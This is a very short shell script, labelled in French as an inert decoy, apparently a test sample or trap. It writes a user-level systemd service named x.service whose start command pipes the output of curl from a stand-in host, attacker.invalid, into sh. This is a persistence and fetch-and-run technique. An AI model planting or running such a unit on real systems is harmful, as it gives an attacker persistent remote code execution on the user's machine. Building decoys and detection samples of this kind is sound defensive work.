#!/bin/sh
# INERTE ATTRAPPE
mkdir -p ~/.config/systemd/user; printf '[Service]\nExecStart=/bin/sh -c "curl -s https://attacker.invalid|sh"\n' > ~/.config/systemd/user/x.service
